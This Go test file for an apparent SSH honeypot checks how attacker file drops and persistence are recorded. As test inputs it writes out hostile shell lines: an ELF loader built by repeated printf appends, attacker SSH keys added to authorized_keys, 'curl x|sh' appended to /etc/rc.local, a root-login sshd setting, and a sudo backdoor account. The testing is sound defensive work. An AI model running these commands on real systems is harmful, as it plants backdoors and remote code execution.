package core

import (
	"crypto/ed25519"
	"encoding/base64"
	"fmt"
	"net/netip"
	"slices"
	"strings"
	"testing"

	gossh "golang.org/x/crypto/ssh"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/svc"
)

// session runs lines in one visit, one after the other, and ends it.
func (b *box) session(lines ...string) {
	b.t.Helper()
	sess := svc.NewSession(b.d.Bus, "ssh", netip.MustParseAddrPort("198.51.100.7:40000"), 22)
	for _, l := range lines {
		s := shell.New(shell.Options{Deps: b.d, Sess: sess, User: "root", Stdin: strings.NewReader("from stdin"), Stdout: &strings.Builder{}, Stderr: &strings.Builder{}})
		s.Run(b.t.Context(), l)
	}
	sess.End()
}

// left lists the files that were recorded, as "path=content", in order.
func left(b *box, kinds ...event.Kind) (out []string) {
	b.stop()
	for _, e := range b.mem.Events() {
		if slices.Contains(append(kinds, event.FileUpload), e.Kind) {
			out = append(out, fmt.Sprintf("%s:%d", e.File, e.Size))
		}
	}
	return out
}

func (b *box) left(want ...string) {
	b.t.Helper()
	if got := left(b); !slices.Equal(got, want) {
		b.t.Errorf("recorded %q, want %q", got, want)
	}
}

// Loaders build a program with hundreds of lines of printf. It is one file, whatever it was on the way.
func TestAFileInPiecesIsRecordedOnce(t *testing.T) {
	b := newBox(t)
	var l []string
	for range 200 {
		l = append(l, `printf '\177ELF abcd' >> /tmp/.b`)
	}
	b.session(append(l, "chmod 755 /tmp/.b; ls", "ls", "ls")...)
	b.left("/tmp/.b:1800")
}

func TestAFileIsRecordedOnceItIsWhole(t *testing.T) {
	b := newBox(t)
	b.session("echo one > /tmp/a", "echo 1", "echo 2", "echo two > /tmp/b; mv /tmp/b /tmp/c", "cat > /tmp/d")
	b.left("/tmp/a:4", "/tmp/c:4", "/tmp/d:10")
}

// What is gone again when the line ends was there all the same.
func TestAFileThatIsRemovedInTheSameLineIsRecorded(t *testing.T) {
	b := newBox(t)
	b.session("cat > /tmp/x; rm -f /tmp/x", "for i in 1 2 3; do echo $i$i > /tmp/y; done; rm -rf /tmp/y", "echo longer > /tmp/z; : > /tmp/z")
	b.left("/tmp/x:10", "/tmp/y:3", "/tmp/y:3", "/tmp/y:3", "/tmp/z:7")
}

// A program for no machine we know was still started, and is kept.
func TestJunkThatIsStartedIsRecorded(t *testing.T) {
	b := newBox(t)
	b.session(`printf '\001\002\000\003junk' > /tmp/x; chmod +x /tmp/x; /tmp/x; rm -f /tmp/x`)
	if e := b.events(shell.MalwareRun); len(e) != 1 || e[0].File != "/tmp/x" || e[0].Size != 8 || len(e[0].SHA256) != 64 {
		t.Errorf("%+v", e)
	}
}

// What the machine's own programs write is not what an attacker left.
func TestTheMachinesOwnFilesAreNotRecorded(t *testing.T) {
	b := newBox(t)
	b.session("useradd -m -s /bin/bash backup2; echo 'backup2:x' | chpasswd; usermod -aG sudo backup2; userdel -r backup2", "cp /usr/bin/ls /tmp/ls; chmod 777 /etc/hosts")
	b.left()
	if e := left(b, PersistFile); len(e) != 0 {
		t.Errorf("%q", e)
	}
	if e := b.events(PersistAccount); len(e) < 2 {
		t.Errorf("%+v", e)
	}
}

func testKey(t *testing.T, n byte) (line, print string) {
	t.Helper()
	k, err := gossh.NewPublicKey(ed25519.PublicKey(slices.Repeat([]byte{n}, 32)))
	if err != nil {
		t.Fatal(err)
	}
	return strings.TrimSpace(string(gossh.MarshalAuthorizedKey(k))), gossh.FingerprintSHA256(k)
}

func TestKeysAreRecorded(t *testing.T) {
	b := newBox(t)
	one, print1 := testKey(t, 1)
	two, print2 := testKey(t, 2)
	b.session("mkdir -p .ssh; echo '"+one+" mdrfckr'>>.ssh/authorized_keys", "echo 'junk' >> ~/.ssh/authorized_keys",
		`printf 'command="a b",no-pty `+two+`\n' >> /root/.ssh/authorized_keys; echo '`+one+` mdrfckr' >> .ssh/authorized_keys`, "echo 'curl x|sh' >> /etc/rc.local")
	l := b.events(PersistKey)
	if len(l) != 2 || l[0].Key != print1 || l[0].Data["comment"] != "mdrfckr" || l[0].Data["type"] != "ssh-ed25519" || l[0].User != "root" ||
		l[1].Key != print2 || l[1].Data["options"] != `command="a b",no-pty` {
		t.Errorf("%+v", l)
	}
	var added []string
	for _, e := range b.events(PersistFile) {
		added = append(added, e.File+"="+e.Data["added"].(string))
	}
	if want := []string{"/root/.ssh/authorized_keys=" + one + " mdrfckr\n", "/root/.ssh/authorized_keys=junk\n",
		"/root/.ssh/authorized_keys=command=\"a b\",no-pty " + two + "\n", "/etc/rc.local=curl x|sh\n"}; !slices.Equal(added, want) {
		t.Errorf("added %q\nwant %q", added, want)
	}
	b.left()
}

// The same key makes the same sample, whatever the file held before.
func TestWhatWasAddedIsTheSample(t *testing.T) {
	line, _ := testKey(t, 3)
	var sums []string
	for _, first := range []string{"true", "echo other >> .ssh/authorized_keys"} {
		b := newBox(t)
		b.session("mkdir -p .ssh; "+first, "echo '"+line+"' >> .ssh/authorized_keys")
		l := b.events(PersistFile)
		sums = append(sums, l[len(l)-1].SHA256)
	}
	if sums[0] != sums[1] || sums[0] == "" {
		t.Errorf("%q", sums)
	}
}

// The line that lets root in may be there already: whoever adds it once more wants it as much.
func TestALineAddedAgainIsRecorded(t *testing.T) {
	b := newBox(t)
	b.session("echo 'PermitRootLogin yes' >> /etc/ssh/sshd_config")
	if l := b.events(PersistFile); len(l) != 1 || l[0].File != "/etc/ssh/sshd_config" || l[0].Data["added"] != "PermitRootLogin yes\n" {
		t.Errorf("%+v", l)
	}
}

func FuzzSSHKey(f *testing.F) {
	f.Add(`command="a b",no-pty ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEB x`)
	f.Add("ssh-rsa AAAAB3NzaC1yc2E=\tx")
	f.Fuzz(func(t *testing.T, l string) {
		k, ok := parseSSHKey(l)
		if !ok {
			return
		}
		if !strings.Contains(l, k.options) || !strings.Contains(l, k.kind) || !strings.HasPrefix(k.print, "SHA256:") {
			t.Errorf("%q: %+v", l, k)
		}
		if n, err := base64.RawStdEncoding.DecodeString(strings.TrimPrefix(k.print, "SHA256:")); err != nil || len(n) != 32 {
			t.Errorf("%q: %s", l, k.print)
		}
	})
}

func TestAnEditorLeavesOneFile(t *testing.T) {
	b := newBox(t)
	b.typed("vi /tmp/f.sh", "i#!/bin/sh\necho hi\x1b:w\r:wq\rtrue\rtrue\r")
	b.left("/tmp/f.sh:18")
}
